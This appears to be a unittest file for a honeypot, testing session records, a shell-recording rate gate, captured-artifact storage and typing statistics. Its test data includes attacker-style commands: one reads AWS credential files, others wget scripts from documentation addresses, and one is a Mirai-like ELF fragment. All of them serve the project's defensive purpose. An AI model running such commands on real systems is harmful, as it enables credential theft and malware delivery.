"""Stage97: sessions, the shell recording gate, artifacts, typing statistics and counted drops.

Every address here is a documentation address. Nothing a test sends is run: the pretend shell answers
from text, and artifact bytes are only stored and read back."""
from __future__ import annotations

import asyncio
import hashlib
import importlib
import json
import logging
import os
import re
import socket
import sqlite3
import struct
import subprocess
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

import paramiko

from uninvited import __main__ as main_mod
from uninvited import configcheck, core, linuxshell, listeners, potlisteners, tlsfp
from uninvited.core import Conn, Knock, Ledger, ShellGate
from uninvited.ssh_pot import SshPot
from uninvited.store import Store

ROOT = Path(__file__).resolve().parent.parent
IP = "203.0.113.7"
SHA_A = hashlib.sha256(b"A").hexdigest()


def temp_store() -> Store:
    return Store(os.path.join(tempfile.mkdtemp(), "t.db"))


def shell_knock(cmd: str, ip: str = IP, proto: str = "TNET", sid: str | None = None, **step) -> Knock:
    entry = {"cmd": cmd, "out": "", "honey": False, "prompt": "#", "fetch": [], "persist": [], "reuse": False}
    entry.update(step)
    k = Knock(proto=proto, ip=ip, port=23, username="root", lines=[("shell", cmd)],
              detail={"shell": [entry], "emulated": "linux-shell"})
    k.sid = sid
    return k


def old_schema() -> str:
    """The schema as committed (before this stage), read from git; the test is skipped without it."""
    try:
        src = subprocess.run(["git", "show", "HEAD:uninvited/store.py"], cwd=ROOT, capture_output=True,
                             timeout=30, check=True).stdout.decode("utf-8")
    except (OSError, subprocess.SubprocessError) as exc:
        raise unittest.SkipTest(f"git is not available: {exc}") from None
    found = re.search(r'SCHEMA = """(.*?)"""', src, re.S)
    if not found:
        raise unittest.SkipTest("no SCHEMA in the committed store.py")
    return found.group(1)


class MigrationTests(unittest.TestCase):
    def test_an_old_database_opens_with_nothing_lost_and_old_readers_work(self):
        schema = old_schema()
        if "sessions" in schema:
            self.skipTest("the committed schema already has sessions")
        path = os.path.join(tempfile.mkdtemp(), "old.db")
        db = sqlite3.connect(path)
        db.executescript(schema)
        detail = json.dumps({"shell": [{"cmd": "uname -a", "out": "Linux", "honey": False, "prompt": "#"}],
                             "emulated": "linux-shell"})
        for i in range(40):
            db.execute(
                "INSERT INTO knocks(ts, proto, ip, port, username, password, iso, country, region, city, isp, "
                "lines, detail, kind) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                (1700000000 + i, "TNET" if i % 2 else "SSH", f"198.51.100.{i % 5 + 1}", 23, "root",
                 "123456" if i % 3 else None, "NL", "Netherlands", "", "", "Example Net",
                 json.dumps([["shell", "uname -a"]]), detail, "attack"))
        db.execute("INSERT INTO counters(kind, proto, key, label, count, first_ts, last_ts) "
                   "VALUES ('total','ALL','total','total',40,1700000000,1700000039)")
        db.commit()
        cols = [r[1] for r in db.execute("PRAGMA table_info(knocks)")]
        self.assertNotIn("sid", cols)
        db.close()

        store = Store(path)
        try:
            self.assertEqual(store._one("SELECT COUNT(*) AS n FROM knocks")["n"], 40)
            self.assertEqual(store._one("SELECT COUNT(*) AS n FROM knocks WHERE sid IS NOT NULL")["n"], 0)
            tables = {r["name"] for r in store._all("SELECT name FROM sqlite_master WHERE type='table'")}
            self.assertLessEqual({"sessions", "cmd_repeats", "artifacts", "tallies"}, tables)
            feed = store.feed("ALL", 10)
            self.assertEqual(len(feed), 10)
            self.assertEqual(set(feed[0]), {"ts", "proto", "ip", "port", "iso", "country", "region", "city", "lat",
                                            "lng", "asn", "isp", "lines", "user", "pass"})
            ev = store.evidence("198.51.100.1")
            self.assertTrue(ev["found"])
            self.assertEqual(ev["events"][0]["what"], "ran: uname -a")
            self.assertEqual(store.actor("198.51.100.1")["hits"], 8)
            self.assertEqual(store.totals()["total"], 40)
            self.assertEqual(store.session_events("nothing"), [])
            self.assertIsNone(store.session("nothing"))
            self.assertEqual(store.sessions_for("198.51.100.1"), [])
            # A new event beside the old rows.
            store.record(shell_knock("id", ip="198.51.100.1", sid="aaaaaaaaaaaaaaaa"))
            self.assertEqual(store._one("SELECT COUNT(*) AS n FROM knocks")["n"], 41)
            self.assertEqual(len(store.session_events("aaaaaaaaaaaaaaaa")), 1)
        finally:
            store.close()
        again = Store(path)                       # idempotent: a second start changes nothing
        try:
            self.assertEqual(again._one("SELECT COUNT(*) AS n FROM knocks")["n"], 41)
            cols = [r["name"] for r in again._all("PRAGMA table_info(knocks)")]
            self.assertEqual(cols.count("sid"), 1)
        finally:
            again.close()

    def test_pages_and_feeds_still_import(self):
        names = [p.stem for p in (ROOT / "uninvited").glob("pages_*.py")] + ["feeds", "app", "casefile", "campaigns"]
        self.assertGreater(len(names), 5)
        for name in names:
            importlib.import_module(f"uninvited.{name}")

    def test_read_functions_keep_their_shapes_for_rows_without_a_session(self):
        store = temp_store()
        try:
            k = Knock(proto="SSH", ip=IP, port=22, username="root", password="x", detail={"auth_method": "password"})
            stats = store.record(k)
            self.assertEqual(set(stats), {"loc", "isp", "ip", "user", "pass", "cred"})
            self.assertIsNone(store._one("SELECT sid FROM knocks")["sid"])
            self.assertEqual(set(store.boards()), set(store.boards("SSH")))
            self.assertEqual(store.top("user")[0]["key"], "root")
            self.assertEqual(set(k.public()), {"ts", "proto", "ip", "port", "user", "pass", "lines", "iso", "country",
                                               "region", "city", "lat", "lng", "asn", "isp", "kind", "label", "rdns",
                                               "mirai", "hassh", "ja3", "cred"})
        finally:
            store.close()


class GateTests(unittest.TestCase):
    def setUp(self):
        self.now = [1000.0]
        self.gate = ShellGate(repeat_keep=5, per_minute=120, per_hour=1500, clock=lambda: self.now[0])

    def test_a_repeated_line_is_kept_five_times_an_hour_then_collapsed(self):
        got = [self.gate.decide(shell_knock("start"))[0] for _ in range(8)]
        self.assertEqual(got, [True] * 5 + [False] * 3)
        self.assertEqual(self.gate.decide(shell_knock("start"))[1], "repeat")
        self.assertTrue(self.gate.decide(shell_knock("  start  "))[0] is False)       # whitespace does not make it new
        self.assertTrue(self.gate.decide(shell_knock("start", ip="203.0.113.8"))[0])   # another address has its own count
        self.assertTrue(self.gate.decide(shell_knock("uname -a"))[0])
        self.now[0] += 3601                                                           # the hour rolls on
        self.assertTrue(self.gate.decide(shell_knock("start"))[0])

    def test_the_minute_and_hour_budgets(self):
        gate = ShellGate(repeat_keep=5, per_minute=10, per_hour=25, clock=lambda: self.now[0])
        kept = [gate.decide(shell_knock(f"echo {i}")) for i in range(12)]
        self.assertEqual([k for k, _ in kept], [True] * 10 + [False] * 2)
        self.assertEqual(kept[-1][1], "per_minute")
        self.now[0] += 61
        kept = [gate.decide(shell_knock(f"echo b{i}")) for i in range(10)]
        self.assertTrue(all(k for k, _ in kept))
        self.now[0] += 61
        kept = [gate.decide(shell_knock(f"echo c{i}")) for i in range(8)]
        self.assertEqual([k for k, _ in kept], [True] * 5 + [False] * 3)
        self.assertEqual(kept[-1][1], "per_hour")
        self.now[0] += 3600
        self.assertTrue(gate.decide(shell_knock("echo d"))[0])

    def test_only_typed_commands_are_gated(self):
        self.assertTrue(core.is_shell_event(shell_knock("id")))
        web = shell_knock("whoami", proto="IIS")
        web.detail.update({"method": "POST", "path": "/x.aspx", "exploit": "Web Shell Command"})
        self.assertFalse(core.is_shell_event(web))                       # a request that carries a command is a request
        self.assertFalse(core.is_shell_event(Knock(proto="SSH", ip=IP, port=22, username="root", password="x")))

    def test_zero_turns_a_limit_off(self):
        gate = ShellGate(repeat_keep=0, per_minute=0, per_hour=0, clock=lambda: self.now[0])
        self.assertTrue(all(gate.decide(shell_knock("start"))[0] for _ in range(500)))

    def test_what_is_always_kept(self):
        for _ in range(5):
            self.gate.decide(shell_knock("cat /root/.aws/credentials"))
        self.assertFalse(self.gate.decide(shell_knock("cat /root/.aws/credentials"))[0])
        self.assertEqual(self.gate.decide(shell_knock("cat /root/.aws/credentials", honey=True)), (True, "honey"))
        self.assertEqual(self.gate.decide(shell_knock("cat /root/.aws/credentials", reuse=True)), (True, "reuse"))
        self.assertEqual(self.gate.decide(shell_knock("cat /root/.aws/credentials",
                                                      persist=[{"kind": "cron", "what": "x"}])), (True, "persist"))
        marked = shell_knock("cat /root/.aws/credentials")
        marked.detail["honey_reuse"] = {"what": "AWS key", "where": "TNET"}
        self.assertEqual(self.gate.decide(marked), (True, "reuse"))

    def test_a_new_download_address_or_file_is_kept_once(self):
        line = "wget hxxp://198.51.100.20/a.sh"
        for _ in range(5):
            self.gate.decide(shell_knock(line))
        self.assertFalse(self.gate.decide(shell_knock(line))[0])
        fetch = [{"tool": "wget", "url": "hxxp://198.51.100.20/b.sh", "file": "b.sh", "size": 1}]
        self.assertEqual(self.gate.decide(shell_knock(line, fetch=fetch)), (True, "url"))
        self.assertFalse(self.gate.decide(shell_knock(line, fetch=fetch))[0])          # the same address again is a repeat
        k = shell_knock(line)
        k.artifacts = [{"sha256": SHA_A, "data": b"A"}]
        self.assertEqual(self.gate.decide(k), (True, "artifact"))
        k = shell_knock(line)
        k.artifacts = [{"sha256": SHA_A, "data": b"A"}]
        self.assertFalse(self.gate.decide(k)[0])

    def test_settings_come_from_the_config_with_defaults(self):
        self.assertEqual(core.shell_record_settings(core.Config({})),
                         {"repeat_keep": 5, "per_minute": 120, "per_hour": 1500})
        cfg = core.Config({"shell": {"record": {"per_minute": 7}}})
        self.assertEqual(core.shell_record_settings(cfg), {"repeat_keep": 5, "per_minute": 7, "per_hour": 1500})
        gate = ShellGate.from_cfg(cfg)
        self.assertEqual((gate.repeat_keep, gate.per_minute, gate.per_hour), (5, 7, 1500))
        self.assertEqual(core.artifact_settings(core.Config({})), {"max_bytes": 262144, "max_rows": 20000})
        errors, _warn = configcheck.check({"shell": {"record": {"per_minit": 1}, "reply_delay_ms": 9000},
                                           "artifacts": {"max_rows": 0}})
        text = "\n".join(errors)
        self.assertIn("shell.record.per_minit", text)
        self.assertIn("shell.reply_delay_ms", text)
        self.assertIn("artifacts.max_rows", text)
        errors, _warn = configcheck.check({"shell": {"record": {"repeat_keep": 3}, "reply_delay_ms": 50},
                                           "artifacts": {"max_bytes": 0, "max_rows": 10}})
        self.assertFalse([e for e in errors if "shell" in e or "artifacts" in e])


class CollapseTests(unittest.TestCase):
    def setUp(self):
        self.store = temp_store()

    def tearDown(self):
        self.store.close()

    def test_a_collapsed_line_is_counted_everywhere_and_stored_nowhere_else(self):
        sid = "bbbbbbbbbbbbbbbb"
        self.store.record(shell_knock("start", sid=sid))
        before = self.store.totals()["total"]
        for _ in range(3):
            self.store.collapse(shell_knock("start", sid=sid), "repeat")
        self.store.collapse(shell_knock("x" * 900, sid=sid), "per_minute")
        self.assertEqual(self.store._one("SELECT COUNT(*) AS n FROM knocks")["n"], 1)
        self.assertEqual(self.store.totals()["total"], before)                 # public totals are not touched
        self.assertEqual(self.store.actor(IP)["hits"], 1)
        rows = self.store.cmd_repeats(IP)
        self.assertEqual([(r["cmd"][:5], r["count"], r["last_sid"], r["proto"]) for r in rows],
                         [("start", 3, sid, "TNET"), ("xxxxx", 1, sid, "TNET")])
        self.assertEqual(len(rows[1]["cmd"]), 600)
        sess = self.store.session(sid)
        self.assertEqual((sess["recorded"], sess["collapsed"]), (1, 4))
        for proto in ("ALL", "TNET"):
            row = self.store._one("SELECT count FROM counters WHERE kind='collapsed' AND proto=? AND key='shell'",
                                  (proto,))
            self.assertEqual(row["count"], 4)
        health = self.store.health()
        self.assertEqual(health["collapsed"]["last"]["count"], 4)
        self.assertEqual(health["collapsed"]["total"]["count"], 4)
        self.assertEqual(health["collapsed"]["process"]["by_proto"], {"TNET": 4})
        self.assertEqual(health["collapsed"]["why"]["total"], {"per_minute": 1, "repeat": 3})

    def test_counters_of_what_was_left_out_survive_the_counter_prune(self):
        self.store.collapse(shell_knock("start"), "repeat")
        self.store.count("drop", "SSH", "emit_failed")
        with mock.patch("uninvited.store.COUNTER_BUDGET", 0):
            self.store.prune_counters()
        health = self.store.health()
        self.assertEqual(health["collapsed"]["total"]["count"], 1)
        self.assertEqual(health["drop"]["total"]["by_key"], {"emit_failed": 1})

    def test_an_old_hour_is_in_the_total_and_not_in_the_last_day(self):
        self.store.count("drop", "TNET", "max_connections", 5, ts=time.time() - 3 * 86400)
        self.store.count("drop", "TNET", "max_connections", 2)
        health = self.store.health()
        self.assertEqual(health["drop"]["total"]["count"], 7)
        self.assertEqual(health["drop"]["last"]["count"], 2)
        self.assertEqual(health["drop"]["last"]["by_proto"], {"TNET": 2})

    def test_the_funnel_stores_five_and_counts_the_rest(self):
        class Geo:
            def lookup(self, ip):
                return {"iso": "NL", "country": "Netherlands"}

            def nowhere(self):
                return {}

        class Classifier:
            async def classify(self, ip):
                return {"kind": "attack", "label": None, "rdns": None, "confirmed": False}

        class Hub:
            def __init__(self):
                self.seen = []

            async def publish(self, knock, stats):
                self.seen.append(knock)

        hub, ledger = Hub(), Ledger()
        now = [5000.0]
        gate = ShellGate(clock=lambda: now[0])

        async def go():
            emit = main_mod.make_emit(self.store, Geo(), Classifier(), hub, gate=gate, ledger=ledger)
            conn = Conn("TNET", IP, 23, ledger)
            conn.open(user="root", password="123456", auth="password", login_ok=True)
            for _ in range(30):
                await emit(conn.stamp(shell_knock("start")))
            await emit(conn.stamp(shell_knock("start", honey=True)))           # bait: kept whatever the count
            await emit(Knock(proto="TNET", ip=IP, port=23, username="root", password="123456"))   # not a command
            conn.commands = 31
            conn.close("client_closed")
            return conn

        conn = asyncio.run(go())
        self.store.flush(ledger)
        self.assertEqual(self.store._one("SELECT COUNT(*) AS n FROM knocks")["n"], 7)
        self.assertEqual(len(hub.seen), 7)
        sess = self.store.session(conn.sid)
        self.assertEqual((sess["commands"], sess["recorded"], sess["collapsed"]), (31, 6, 25))
        self.assertEqual(sess["end_reason"], "client_closed")
        self.assertEqual(sess["password"], "123456")
        self.assertEqual(self.store.cmd_repeats(IP)[0]["count"], 25)
        self.assertEqual(sess["start_ts"], round(conn.start, 3))               # the decoy's own sub-second start is kept
        self.assertGreaterEqual(sess["end_ts"], sess["start_ts"])
        events = self.store.session_events(conn.sid)
        self.assertEqual([e["detail"]["seq"] for e in events], [1, 2, 3, 4, 5, 31])
        self.assertNotIn("password", json.dumps(events[0]["detail"]))


class ArtifactTests(unittest.TestCase):
    def setUp(self):
        self.store = temp_store()

    def tearDown(self):
        self.store.close()

    def art(self, data: bytes, **more) -> dict:
        base = {"path": "/tmp/.x", "sha256": hashlib.sha256(data).hexdigest(), "size": len(data), "kind": "elf",
                "arch": "arm", "data": data, "how": "echo"}
        base.update(more)
        return base

    def test_stored_once_counted_after_and_never_put_in_the_event(self):
        data = b"\x7fELF\x01\x01\x01\x00" + b"\x00" * 8 + b"/bin/busybox MIRAI\x00ab\x00GET /bins/arm7 HTTP/1.0\x00"
        k = shell_knock("echo -ne '\\x7fELF' > /tmp/.x")
        k.artifacts = core.artifact_list([self.art(data)])
        k.detail["artifacts"] = core.artifact_meta(k.artifacts)
        self.store.record(k)
        k2 = shell_knock("cp /tmp/.x /var/run/y", ip="203.0.113.9")
        k2.artifacts = core.artifact_list([self.art(data, path="/var/run/y")])
        self.store.record(k2)
        row = self.store.artifact(hashlib.sha256(data).hexdigest(), data=True)
        self.assertEqual((row["count"], row["size"], row["kind"], row["arch"], row["how"], row["proto"]),
                         (2, len(data), "elf", "arm", "echo", "TNET"))
        self.assertEqual(row["sources"], [IP, "203.0.113.9"])
        self.assertEqual(row["paths"], ["/tmp/.x", "/var/run/y"])
        self.assertEqual(row["data"], data)
        self.assertEqual(row["strings"], ["/bin/busybox MIRAI", "GET /bins/arm7 HTTP/1.0"])
        self.assertEqual(self.store._one("SELECT COUNT(*) AS n FROM artifacts")["n"], 1)
        stored = json.loads(self.store._one("SELECT detail FROM knocks ORDER BY id LIMIT 1")["detail"])
        self.assertEqual(stored["artifacts"], [{"path": "/tmp/.x", "sha256": row["sha256"], "size": len(data),
                                                "kind": "elf", "arch": "arm"}])
        self.assertNotIn("data", self.store.artifacts()[0])

    def test_the_byte_cap_the_row_cap_and_the_lists(self):
        self.store.artifact_max_bytes, self.store.artifact_max_rows = 16, 200
        big = b"A" * 100
        self.store.keep_artifact(self.art(big), IP, "TNET")
        row = self.store.artifact(hashlib.sha256(big).hexdigest(), data=True)
        self.assertEqual((len(row["data"]), row["size"]), (16, 100))
        self.assertEqual(self.store.health()["drop"]["total"]["by_key"], {"artifact_truncated": 1})
        for i in range(60):
            self.store.keep_artifact(self.art(big, path=f"/tmp/f{i}"), f"198.51.100.{i}", "TNET")
        row = self.store.artifact(hashlib.sha256(big).hexdigest())
        self.assertEqual((len(row["sources"]), len(row["paths"]), row["count"]), (50, 10, 61))
        for i in range(210):
            self.store.keep_artifact(self.art(b"file %d" % i), IP, "TNET", ts=1000 + i)
        self.assertLessEqual(self.store._one("SELECT COUNT(*) AS n FROM artifacts")["n"], 200)
        self.assertIsNotNone(self.store.artifact(hashlib.sha256(big).hexdigest()))      # the most repeated stays
        self.assertIsNone(self.store.artifact(hashlib.sha256(b"file 0").hexdigest()))   # the oldest single one went

    def test_strings_and_the_one_shape(self):
        self.assertEqual(core.printable_strings(b"\x00short\x01long enough\x02" + b"z" * 300),
                         ["long enough", "z" * 200])
        many = b"\x00".join(b"string-%04d" % i for i in range(500))
        self.assertEqual(len(core.printable_strings(many)), 200)
        arts = core.artifact_list([{"path": "/a", "data": b"A"}, "junk", {"path": "/b"}, {"sha256": "ZZ", "data": "text"}])
        self.assertEqual([a["sha256"] for a in arts], [SHA_A, hashlib.sha256(b"text").hexdigest()])
        self.assertEqual(arts[0]["size"], 1)

    def test_files_found_at_the_close_of_a_session_go_through_the_ledger(self):
        ledger = Ledger()
        found = [{"path": "/tmp/late", "sha256": SHA_A, "size": 1, "kind": "script", "arch": "", "data": b"A"}]
        with mock.patch.object(linuxshell, "session_artifacts", lambda sess: found, create=True):
            arts = core.session_files(object())
        self.assertEqual(arts[0]["how"], "close")
        ledger.artifact(arts[0], IP, "TNET", "cccccccccccccccc")
        self.store.flush(ledger)
        self.assertEqual(self.store.artifact(SHA_A)["how"], "close")
        with mock.patch.object(linuxshell, "session_artifacts", mock.Mock(side_effect=RuntimeError), create=True):
            self.assertEqual(core.session_files(object()), [])


class TypingTests(unittest.TestCase):
    def test_a_person_and_a_script(self):
        typed = core.typing_stats([(0.0, 1), (0.12, 1), (0.50, 1), (0.61, 0)], backspaces=1)
        self.assertEqual(typed, {"keys": 3, "ms_total": 610, "gap_ms_median": 120, "gap_ms_max": 380,
                                 "backspaces": 1, "paste": False, "ctrl_c": 0})
        pasted = core.typing_stats([(3.0, 40)])
        self.assertEqual((pasted["paste"], pasted["keys"], pasted["ms_total"]), (True, 40, 0))
        self.assertTrue(core.typing_stats([])["paste"])

    def test_the_telnet_terminal(self):
        class Writer:
            def __init__(self):
                self.out = b""

            def write(self, data):
                self.out += data

        w = Writer()
        term = listeners.TelnetTerminal(w)
        buf = term(b"", bytes([255, 253, 1, 255, 253, 3]) + b"ro")        # DO ECHO, DO SGA, then typing
        buf = term(buf, b"ox\x7ft\r\x00")
        self.assertEqual(buf, b"root\n")
        self.assertEqual(w.out, b"roox\x08 \x08t\r\n")
        term.hidden = True
        w.out = b""
        buf = term(b"", b"s3cret\r\n")
        self.assertEqual((buf, w.out), (b"s3cret\n", b"\r\n"))             # a password is never echoed
        term.hidden = False
        self.assertEqual(term(b"", b"abc\x03"), b"\x03\n")                   # Ctrl-C throws the line away
        self.assertEqual(term(b"", bytes([255, 244])), b"\x03\n")            # and so does Interrupt Process
        self.assertEqual(term(b"", b"one\rtwo\n"), b"one\ntwo\n")            # a bare CR ends a line too
        self.assertEqual(term(b"", bytes([255, 250, 31, 0, 80, 0, 24, 255, 240]) + b"x\n"), b"x\n")
        self.assertEqual(term.take_counts(), (1, 2))
        w.out = b""
        term(b"", bytes([255, 254, 1]) + b"quiet\n")                        # DONT ECHO: the client echoes itself
        self.assertEqual(w.out, b"")


class Collector:
    def __init__(self):
        self.knocks: list[Knock] = []

    async def __call__(self, knock):
        self.knocks.append(knock)


class TelnetSessionTests(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        linuxshell.SESSIONS.items.clear()
        self.emit = Collector()
        self.ledger = Ledger()
        self.listener = listeners.TelnetListener({"port": 0}, self.emit, asyncio.Semaphore(10))
        self.listener.ledger = self.ledger
        self.server = await asyncio.start_server(self.listener._wrap, "127.0.0.1", 0)
        self.port = self.server.sockets[0].getsockname()[1]

    async def asyncTearDown(self):
        self.server.close()

    async def until(self, reader, marker, secs=8):
        buf = b""
        end = time.time() + secs
        while marker not in buf and time.time() < end:
            chunk = await asyncio.wait_for(reader.read(4096), secs)
            if not chunk:
                break
            buf += chunk
        return buf

    async def login(self, password=b"123456"):
        reader, writer = await asyncio.open_connection("127.0.0.1", self.port)
        head = await self.until(reader, b"login: ")
        writer.write(b"root\r\n")
        head += await self.until(reader, b"Password: ")
        writer.write(password + b"\r\n")
        welcome = await self.until(reader, b"# ")
        return reader, writer, head, welcome

    async def session_row(self, wait=3.0):
        end = time.time() + wait
        while time.time() < end:
            _t, sessions, _a = self.ledger.drain()
            for sid, row in sessions.items():
                self.ledger.session(sid, **row)                     # put it back for a later look
                if "end_reason" in row:
                    return sid, row
            await asyncio.sleep(0.05)
        self.fail("the session was never closed")

    async def test_login_shell_and_exit(self):
        reader, writer, head, welcome = await self.login()
        self.assertEqual(head[:6], bytes([255, 251, 1, 255, 251, 3]))       # WILL ECHO, WILL SUPPRESS-GO-AHEAD
        self.assertIn(b"root\r\n", head)                                    # the name is echoed
        self.assertNotIn(b"123456", welcome)                                # the password is not
        writer.write(b"uname -a\r\n")
        body = await self.until(reader, b"# ")
        self.assertIn(b"uname -a\r\n", body)                                # a loader that sends whole lines is echoed
        self.assertIn(b"Linux", body)
        writer.write(b"exit\r\n")
        sid, row = await self.session_row()
        writer.close()
        self.assertEqual(row["end_reason"], "exit")
        self.assertEqual((row["proto"], row["ip"], row["user"], row["password"], row["auth"], row["login_ok"]),
                         ("TNET", "127.0.0.1", "root", "123456", "password", True))
        self.assertEqual(row["commands"], 2)
        self.assertGreater(row["bytes_in"], 20)
        self.assertGreater(row["bytes_out"], 100)
        self.assertGreater(row["duration"], 0)
        self.assertRegex(sid, r"^[0-9a-f]{16}$")
        login, first, _last = self.emit.knocks
        self.assertEqual([k.sid for k in self.emit.knocks], [sid] * 3)
        self.assertEqual([k.detail["seq"] for k in self.emit.knocks], [1, 2, 3])
        self.assertEqual(login.password, "123456")
        step = first.detail["shell"][0]
        self.assertEqual(step["cmd"], "uname -a")
        self.assertNotIn("password", step)
        self.assertNotIn("123456", json.dumps(first.detail))
        device = linuxshell.Session(persona=linuxshell.persona_for("127.0.0.1", "telnet"))      # Telnet is a small device
        self.assertEqual(step["out_len"], len(linuxshell.shell("uname -a", device)["out"]))
        self.assertRegex(step["out_sha"], r"^[0-9a-f]{64}$")
        self.assertIs(step["truncated"], False)
        self.assertEqual(step["typing"]["paste"], True)
        self.assertEqual(step["typing"]["keys"], 8)

    async def test_typed_a_key_at_a_time(self):
        reader, writer, _head, _welcome = await self.login()
        for ch in b"idx\x7f\r":
            writer.write(bytes([ch]))
            await writer.drain()
            await asyncio.sleep(0.06)
        body = await self.until(reader, b"# ")
        self.assertIn(b"idx\x08 \x08\r\n", body)
        self.assertIn(b"uid=0(root)", body)
        writer.close()
        _sid, row = await self.session_row()
        self.assertEqual(row["end_reason"], "client_closed")
        step = self.emit.knocks[-1].detail["shell"][0]
        self.assertEqual(step["cmd"], "id")
        typing = step["typing"]
        self.assertEqual((typing["paste"], typing["backspaces"], typing["keys"]), (False, 1, 2))
        self.assertGreaterEqual(typing["ms_total"], 150)
        self.assertGreater(typing["gap_ms_max"], 0)

    async def test_ctrl_d_and_ctrl_c_are_end_reasons(self):
        _reader, writer, _h, _w = await self.login()
        writer.write(b"\x04")
        _sid, row = await self.session_row()
        writer.close()
        self.assertEqual(row["end_reason"], "ctrl_d")
        reader, writer, _h, _w = await self.login()
        writer.write(b"sleep 1\x03")
        body = await self.until(reader, b"^C\r\n")
        self.assertIn(b"^C\r\n", body)
        writer.close()
        end = time.time() + 3
        reasons = set()
        while time.time() < end and "ctrl_c" not in reasons:
            reasons = {r.get("end_reason") for r in self.ledger.drain()[1].values()}
            await asyncio.sleep(0.05)
        self.assertIn("ctrl_c", reasons)

    async def test_the_time_limit_and_the_idle_timeout(self):
        self.listener.max_seconds = 2.2
        _reader, writer, _h, _w = await self.login()
        _sid, row = await self.session_row(5)
        writer.close()
        self.assertEqual(row["end_reason"], "time_limit")

        class Idle:
            timeout = 60
            tap = None
            last_marks: list = []

            async def readline(self, eof=False):
                raise TimeoutError

        class Sink:
            def write(self, data):
                pass

            async def drain(self):
                pass

        ledger = Ledger()
        self.listener.ledger = ledger
        listeners._conn.set(None)
        with self.assertRaises(TimeoutError):
            await self.listener.shell(Idle(), Sink(), "198.51.100.30", 4000, "root", password="123456")
        row = next(iter(ledger.drain()[1].values()))
        self.assertEqual((row["end_reason"], row["commands"]), ("idle_timeout", 0))

    async def test_nothing_is_cut_off_at_sixty_commands(self):
        reader, writer, _h, _w = await self.login()
        for i in range(70):
            writer.write(b"echo %d\r\n" % i)
        writer.write(b"echo done-marker\r\n")
        await self.until(reader, b"done-marker\r\n", 20)
        writer.close()
        _sid, row = await self.session_row()
        self.assertEqual(row["commands"], 71)
        self.assertEqual(sum(1 for k in self.emit.knocks if k.detail.get("shell")), 71)

    async def test_the_new_keys_of_a_shell_reply_and_the_reply_pause(self):
        data = b"#!/bin/sh\nwget hxxp://198.51.100.20/x\n"
        reply = {"cmd": "cat > /tmp/s", "out": "y" * 900, "honey": False, "prompt": "#", "fetch": [], "persist": [],
                 "reuse": False, "reuse_label": "", "known": False, "unknown": ["frobnicate"], "rc": 127,
                 "family": "mirai", "persona": "dvr", "arch": "armv7l", "truncated": True, "delay": 0.2,
                 "artifacts": [{"path": "/tmp/s", "sha256": hashlib.sha256(data).hexdigest(), "size": len(data),
                                "kind": "script", "arch": "", "data": data, "how": "heredoc"}]}

        class Who:
            """A stand-in for the shell's persona: the fields the listener reads, and the real one for the rest."""
            name, arch, hostname = "dvr", "armv7l", "dvr"
            login_banner = "\nDVR-4 login service\n"
            login_prompt, password_prompt = "dvr login: ", "Pass: "
            real = getattr(linuxshell, "persona_for", lambda ip, proto, now=None: None)("198.51.100.1", "ssh")

            def __getattr__(self, name):
                return getattr(type(self).real, name)

        self.listener.cfg["reply_delay_ms"] = 150
        with mock.patch.object(linuxshell, "persona_for", lambda ip, proto, now=None: Who(), create=True), \
                mock.patch.object(linuxshell, "shell", lambda line, sess: dict(reply)):
            reader, writer = await asyncio.open_connection("127.0.0.1", self.port)
            head = await self.until(reader, b"dvr login: ")
            self.assertIn(b"\r\nDVR-4 login service\r\n", head)
            writer.write(b"root\r\n")
            await self.until(reader, b"Pass: ")
            writer.write(b"123456\r\n")
            await self.until(reader, b"# ")
            started = time.monotonic()
            writer.write(b"cat > /tmp/s\r\n")
            await self.until(reader, b"yyy")
            waited = time.monotonic() - started
            writer.close()
            _sid, row = await self.session_row()
        self.assertGreaterEqual(waited, 0.3)                       # the shell's hint plus the configured pause
        self.assertEqual((row["persona"], row["arch"], row["family"]), ("dvr", "armv7l", "mirai"))
        k = self.emit.knocks[-1]
        step = k.detail["shell"][0]
        self.assertEqual((step["known"], step["unknown"], step["rc"], step["family"], step["persona"], step["arch"]),
                         (False, ["frobnicate"], 127, "mirai", "dvr", "armv7l"))
        self.assertEqual((step["out_len"], len(step["out"]), step["truncated"]), (900, 600, True))
        self.assertEqual(step["out_sha"], hashlib.sha256(b"y" * 900).hexdigest())
        self.assertEqual(k.detail["artifacts"], [{"path": "/tmp/s", "sha256": hashlib.sha256(data).hexdigest(),
                                                  "size": len(data), "kind": "script", "arch": ""}])
        self.assertEqual(k.artifacts[0]["data"], data)
        self.assertNotIn("data", json.dumps(k.detail))

    def test_the_pause_is_capped(self):
        self.assertEqual(core.reply_delay({"delay": 30}, 5000), 2.0)
        self.assertEqual(core.reply_delay({"delay": "x"}, None), 0.0)
        self.assertEqual(core.reply_delay({}, 250), 0.25)
        core.apply_runtime(core.Config({"shell": {"reply_delay_ms": 99999}}))
        try:
            self.assertEqual(core.RUNTIME["reply_delay_ms"], 2000)
        finally:
            core.apply_runtime(core.Config({}))
        self.assertEqual(core.RUNTIME["reply_delay_ms"], 0)


class FtpSessionTests(unittest.IsolatedAsyncioTestCase):
    async def test_a_session_row_for_quit_and_for_a_dropped_line(self):
        linuxshell.SESSIONS.items.clear()
        emit, ledger = Collector(), Ledger()
        listener = listeners.FtpListener({"port": 0}, emit, asyncio.Semaphore(10))
        listener.ledger = ledger
        server = await asyncio.start_server(listener._wrap, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        try:
            for last in (b"QUIT\r\n", b""):
                reader, writer = await asyncio.open_connection("127.0.0.1", port)
                await reader.readline()
                writer.write(b"USER root\r\n")
                await reader.readline()
                writer.write(b"PASS 123456\r\n")
                self.assertIn(b"230", await asyncio.wait_for(reader.readline(), 5))
                writer.write(b"PWD\r\n")
                await reader.readline()
                writer.write(last)
                await writer.drain()
                writer.close()
                await asyncio.sleep(0.4)
        finally:
            server.close()
        rows = list(ledger.drain()[1].values())
        self.assertEqual([r["end_reason"] for r in rows], ["quit", "client_closed"])
        self.assertEqual([r["commands"] for r in rows], [2, 1])
        self.assertEqual((rows[0]["proto"], rows[0]["user"], rows[0]["password"]), ("FTP", "root", "123456"))
        sids = {k.sid for k in emit.knocks}
        self.assertEqual(len(sids), 2)
        self.assertTrue(all(k.detail.get("sid") == k.sid and k.detail.get("seq") for k in emit.knocks))


def free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


class SshSessionTests(unittest.IsolatedAsyncioTestCase):
